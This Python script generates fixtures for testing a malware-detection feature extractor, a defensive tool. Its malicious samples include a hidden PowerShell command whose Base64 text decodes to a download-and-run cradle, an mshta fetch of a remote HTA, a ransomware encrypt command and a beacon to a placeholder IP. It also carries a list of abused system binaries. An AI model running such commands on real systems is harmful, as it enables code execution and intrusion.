"""Write schemas/tier1_feature_fixtures.json from the canonical extractor.

Run from starter_scaffold/ml_pipeline:
    python generate_fixtures.py
"""

from __future__ import annotations

import json
from pathlib import Path

from features import FEATURE_NAMES, NUM_FEATURES, extract_features

REPO_ROOT = Path(__file__).resolve().parents[2]
OUTPUT_PATH = REPO_ROOT / "schemas" / "tier1_feature_fixtures.json"


def _window(
    *,
    image_name: str,
    image_path: str,
    command_line: str,
    is_signed: bool,
    signer_name: str | None,
    integrity_level: str,
    lineage: list[str],
    parent_image_name: str,
    metrics: dict,
    dns_domain: str | None,
    seen_in_7day_baseline: bool,
    domain_seen_in_baseline: bool,
    pid: int,
    ppid: int,
) -> dict:
    return {
        "process": {
            "pid": pid,
            "ppid": ppid,
            "image_name": image_name,
            "image_path": image_path,
            "command_line": command_line,
            "is_signed": is_signed,
            "signer_name": signer_name,
            "integrity_level": integrity_level,
            "lineage": lineage,
        },
        "parent_image_name": parent_image_name,
        "metrics_window_60s": metrics,
        "network_detail": {"dns_domain": dns_domain} if dns_domain else None,
        "baseline": {
            "seen_in_7day_baseline": seen_in_7day_baseline,
            "domain_seen_in_baseline": domain_seen_in_baseline,
        },
    }


CASES = [
    {
        "id": "benign_notepad_system32",
        "label": "benign",
        "scenario": "Signed Microsoft Notepad launched from Explorer with no network or file burst.",
        "window": _window(
            image_name="notepad.exe",
            image_path=r"C:\Windows\System32\notepad.exe",
            command_line=r"C:\Windows\System32\notepad.exe C:\Users\Public\notes.txt",
            is_signed=True,
            signer_name="Microsoft Windows",
            integrity_level="medium",
            lineage=["explorer.exe", "notepad.exe"],
            parent_image_name="explorer.exe",
            metrics={
                "child_processes_spawned": 0,
                "files_modified_count": 1,
                "files_renamed_count": 0,
                "avg_written_file_entropy": 3.41,
                "unique_external_ips": 0,
                "outbound_bytes_total": 0,
            },
            dns_domain=None,
            seen_in_7day_baseline=True,
            domain_seen_in_baseline=True,
            pid=4412,
            ppid=1200,
        ),
    },
    {
        "id": "benign_chrome_https",
        "label": "benign",
        "scenario": "Signed Chrome renderer with a short command line and a baseline CDN domain.",
        "window": _window(
            image_name="chrome.exe",
            image_path=r"C:\Program Files\Google\Chrome\Application\chrome.exe",
            command_line=r'"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer',
            is_signed=True,
            signer_name="Google LLC",
            integrity_level="medium",
            lineage=["explorer.exe", "chrome.exe"],
            parent_image_name="explorer.exe",
            metrics={
                "child_processes_spawned": 2,
                "files_modified_count": 3,
                "files_renamed_count": 0,
                "avg_written_file_entropy": 4.12,
                "unique_external_ips": 2,
                "outbound_bytes_total": 18432,
            },
            dns_domain="clients2.google.com",
            seen_in_7day_baseline=True,
            domain_seen_in_baseline=True,
            pid=5520,
            ppid=1200,
        ),
    },
    {
        "id": "malicious_ransomware_burst",
        "label": "malicious",
        "scenario": "Unsigned locker in %TEMP% writing many high-entropy files and renaming documents.",
        "window": _window(
            image_name="locker.exe",
            image_path=r"C:\Users\user\AppData\Local\Temp\locker.exe",
            command_line=r"C:\Users\user\AppData\Local\Temp\locker.exe --encrypt C:\Users\user\Documents",
            is_signed=False,
            signer_name=None,
            integrity_level="medium",
            lineage=["explorer.exe", "locker.exe"],
            parent_image_name="explorer.exe",
            metrics={
                "child_processes_spawned": 1,
                "files_modified_count": 186,
                "files_renamed_count": 174,
                "avg_written_file_entropy": 7.86,
                "unique_external_ips": 1,
                "outbound_bytes_total": 920,
            },
            dns_domain="cdn-update-check.example",
            seen_in_7day_baseline=False,
            domain_seen_in_baseline=False,
            pid=7710,
            ppid=1200,
        ),
    },
    {
        "id": "malicious_encoded_powershell",
        "label": "malicious",
        "scenario": "Microsoft-signed PowerShell with Hidden window and EncodedCommand payload.",
        "window": _window(
            image_name="powershell.exe",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line=(
                "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand "
                "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
                "LgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAyADcALgAwAC4A"
                "MAAuADEALwBhAC4AcABzADEAJwApAA=="
            ),
            is_signed=True,
            signer_name="Microsoft Windows",
            integrity_level="medium",
            lineage=["explorer.exe", "cmd.exe", "powershell.exe"],
            parent_image_name="cmd.exe",
            metrics={
                "child_processes_spawned": 0,
                "files_modified_count": 2,
                "files_renamed_count": 0,
                "avg_written_file_entropy": 5.05,
                "unique_external_ips": 1,
                "outbound_bytes_total": 640,
            },
            dns_domain="pastebin-mirror.example",
            seen_in_7day_baseline=True,
            domain_seen_in_baseline=False,
            pid=8044,
            ppid=6100,
        ),
    },
    {
        "id": "malicious_lolbin_office_spawn",
        "label": "malicious",
        "scenario": "WINWORD.EXE spawning mshta.exe with a remote HTA URL.",
        "window": _window(
            image_name="mshta.exe",
            image_path=r"C:\Windows\System32\mshta.exe",
            command_line=r"mshta.exe https://cdn-docs.example/invoice.hta",
            is_signed=True,
            signer_name="Microsoft Windows",
            integrity_level="medium",
            lineage=["explorer.exe", "outlook.exe", "winword.exe", "mshta.exe"],
            parent_image_name="winword.exe",
            metrics={
                "child_processes_spawned": 1,
                "files_modified_count": 4,
                "files_renamed_count": 0,
                "avg_written_file_entropy": 4.77,
                "unique_external_ips": 1,
                "outbound_bytes_total": 2210,
            },
            dns_domain="cdn-docs.example",
            seen_in_7day_baseline=True,
            domain_seen_in_baseline=False,
            pid=8331,
            ppid=7002,
        ),
    },
    {
        "id": "malicious_unsigned_temp_beacon",
        "label": "malicious",
        "scenario": "Unsigned beacon in %TEMP% calling out to a previously unseen domain.",
        "window": _window(
            image_name="svchost_update.exe",
            image_path=r"C:\Users\user\AppData\Local\Temp\svchost_update.exe",
            command_line=r"C:\Users\user\AppData\Local\Temp\svchost_update.exe --beacon https://198.51.100.77/status",
            is_signed=False,
            signer_name=None,
            integrity_level="medium",
            lineage=["explorer.exe", "svchost_update.exe"],
            parent_image_name="explorer.exe",
            metrics={
                "child_processes_spawned": 0,
                "files_modified_count": 1,
                "files_renamed_count": 0,
                "avg_written_file_entropy": 6.22,
                "unique_external_ips": 3,
                "outbound_bytes_total": 4096,
            },
            dns_domain="status-check-cdn.example",
            seen_in_7day_baseline=False,
            domain_seen_in_baseline=False,
            pid=9012,
            ppid=1200,
        ),
    },
]


def main() -> None:
    cases = []
    for case in CASES:
        features = extract_features(case["window"])
        if len(features) != NUM_FEATURES:
            raise RuntimeError(case["id"])
        cases.append(
            {
                **case,
                "expected_features": features,
            }
        )

    document = {
        "title": "Tier1FeatureFixtures",
        "description": (
            "Canonical telemetry windows and exact 20-float vectors for zero-skew "
            "Python/Rust extractors. Index order matches "
            "schemas/tier1_feature_vector.schema.json."
        ),
        "feature_count": NUM_FEATURES,
        "feature_names": list(FEATURE_NAMES),
        "epsilon": 1e-5,
        "extraction_contract": {
            "cmdline_length": "UTF-8 byte length clipped to 4096",
            "cmdline_shannon_entropy": "Shannon entropy of UTF-8 command-line bytes, clamped 0..8",
            "lineage_depth": "len(lineage) clamped to 1..20; empty lineage is 1",
            "integrity_level_numeric": "untrusted=0, low=1, medium=2, high=3, system=5, unknown=2",
            "domain_seen_in_baseline": "explicit baseline flag; if absent and no dns_domain, 1.0",
            "seen_in_7day_baseline": "explicit baseline flag; missing defaults to 0.0",
            "lolbins": [
                "powershell.exe",
                "pwsh.exe",
                "cmd.exe",
                "wscript.exe",
                "cscript.exe",
                "mshta.exe",
                "rundll32.exe",
                "certutil.exe",
            ],
        },
        "cases": cases,
    }
    OUTPUT_PATH.write_text(json.dumps(document, indent=2) + "\n", encoding="utf-8")
    print(f"Wrote {len(cases)} cases to {OUTPUT_PATH}")


if __name__ == "__main__":
    main()
